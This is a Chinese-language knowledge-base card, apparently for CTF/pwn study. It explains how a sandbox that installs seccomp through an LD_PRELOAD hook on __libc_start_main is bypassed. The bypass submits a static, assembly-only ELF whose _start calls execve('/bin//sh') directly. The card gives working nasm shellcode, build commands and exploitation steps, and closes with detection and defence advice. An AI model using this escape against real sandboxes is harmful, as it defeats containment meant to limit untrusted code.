---
id: binary-pwn-sandbox-escape-ld-preload-libc-start-main-hook-seccomp-assembly-start-execve
title: LD_PRELOAD 劫持 __libc_start_main 装 seccomp 的沙箱：提交不链接 libc 的纯汇编 ELF（_start 直接 syscall execve）绕过 preload 与过滤器
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: ld-preload-libc-start-main-hook-seccomp-assembly-start-execve-bypass
tags:
- pwn
- sandbox-escape
- ld-preload
- seccomp
- assembly
- execve
- libc-start-main
- elf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1391
  verified_at: '2026-12-19T18:49:28+08:00'
  notes: '已对照原文核对：env={"LD_PRELOAD": cwd/scf.so}、scf.so hook __libc_start_main 后 dlopen/dlsym 并 install_syscall_filter 再调原 main、沙箱 inode 读 base64 ELF→chmod+x→process、纯汇编 _start(mov al,59; syscall) 的 1.asm 均与原文一致；“静态 ELF 不走 ld.so preload、不调 __libc_start_main”为对原文做法的机理说明（合理推论）。dedup 仅 related 无重复。'
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-ld-preload-libc-start-main-hook-seccomp-assembly-start-execve/
draft: false
kb_aliases:
- LD_PRELOAD 劫持 __libc_start_main
- scf.so seccomp 绕过
- 纯汇编 _start execve 逃逸
- 不链接 libc 绕过 preload
- nasm 汇编 execve syscall
- 沙箱 preload hook 绕过
---

## 一句话结论

沙箱把提交的 ELF 用 `LD_PRELOAD=scf.so` 启动，scf.so 劫持 `__libc_start_main`（先 `install_syscall_filter()` 装 seccomp 再转调真正 main）来限制程序；但 LD_PRELOAD 和 `__libc_start_main` 只对动态链接、经 libc 启动例程的 ELF 生效——直接提交一个用 nasm + ld 生成、只含 `_start` 的静态 ELF，在 `_start` 里用原始 syscall（`rax=59` → `execve("/bin//sh")`）执行，ld.so 不会加载 preload、seccomp 过滤器从未安装，直接拿到 shell。

## 原理

- 原文沙箱流程：读入 base64 编码的 ELF（限 `len(ELF) > 1048576` 拒绝）→ 写文件 → `os.system("chmod +x %s")` → `process(elfname, env=env)`，其中 `env = {"LD_PRELOAD": os.path.join(os.getcwd(), "scf.so")}`。
- scf.so 的 `__libc_start_main` hook（原文片段）：入口打印 `hook __libc_start_main success!`，`dlopen("libc.so.6", 1)`、`dlsym(handle, "__libc_start_main")`，调用 `install_syscall_filter()`（失败 exit），最后 `return v13(main, argc, ...)` —— 即先装 seccomp syscall 过滤器，再调原 main。
- 为什么能绕：LD_PRELOAD 由动态链接器 ld.so 根据可执行文件的动态段/解释器加载并解析符号；`__libc_start_main` 是动态链接 libc 程序的启动例程。手写汇编 + `ld` 直接链接出来的 ELF 没有动态段、不依赖 libc、入口就是 `_start`：既不经过 ld.so（preload 不加载），也不调用 `__libc_start_main`（hook 不触发），`install_syscall_filter()` 不会执行。
- `_start` 里直接 `mov al, 59; syscall` 即 `execve("/bin//sh", NULL, NULL)`。

## 触发条件

- 沙箱用 LD_PRELOAD 预加载库来 hook `__libc_start_main`/libc 函数并安装 seccomp 限制，而不是用 ptrace/外部 seccomp 或静态检查。
- 沙箱接受任意 ELF（原文 base64 读入 + chmod +x + process），未强制要求动态链接或检查 preload 是否被加载。
- execve 只被 preload 里的过滤器限制（外层内核 seccomp 没拦）。

## 利用步骤

1. 写 nasm 汇编：`global _start`，把 `'/bin//sh'` 压栈、`rdi = rsp`，`rsi = rdx = 0`，`al = 59`，`syscall`。
2. `nasm -f elf64 1.asm -o 1.o && ld 1.o -o 1`（或 `gcc -nostdlib -static`），得到无 libc 依赖的静态 ELF。
3. base64 编码后按沙箱接口提交（原文：发送过去即可）。
4. 进程由 `_start` 直接 execve 起 shell，seccomp 未安装。

## PoC

```asm
; 1.asm  (nasm -f elf64 1.asm -o 1.o ; ld 1.o -o 1)
section .text
  global _start
    _start:
      push rax
      xor rdx, rdx
      xor rsi, rsi
      mov rbx, '/bin//sh'
      push rbx
      push rsp
      pop rdi
      mov al, 59
      syscall
```

```text
# 沙箱读取与启动方式（原文片段）
ELF = sys.stdin.readline()[:-1]          # base64 表示的 ELF
elfname = tofile(ELF)
os.system("chmod +x %s" % elfname)
io = process(elfname, env=env)           # env={"LD_PRELOAD": ".../scf.so"}
```

## 变体与关联

- 绕过要点是“钩子不触发”而不是“过滤被绕过”：静态链接（`gcc -static`）同样不走 ld.so 的 preload 重定向；纯 raw syscall 则连 libc 启动都不需要。
- 关联：`[[binary-pwn-prctl-seccomp-rule-stack-overflow-open-bypass-orw]]`（seccomp 规则本身在栈上被篡改）、`[[binary-pwn-sandbox-escape-5byte-jmp-rel32-backdoor]]` 等；本卡针对“preload hook 型 seccomp 沙箱”。
- 若沙箱额外检查 ELF 动态段/解释器（要求有 libc），这招失效，需另寻 hook 触发前的 syscall 或过滤盲区。

## 检测与防御

- 检测：提交的 ELF 无 PT_INTERP/无动态段（`readelf -l` 无 INTERP、`file` 为 statically linked）却执行 execve；沙箱日志里 preload hook 未打印。
- 防御：在沙箱进程外层（父进程/kernel seccomp、nsjail/firejail 等）施加限制，而不是靠 preload 库的启动例程；对提交 ELF 做静态检查（要求动态链接/白名单解释器）；外层 seccomp 直接禁 execve。
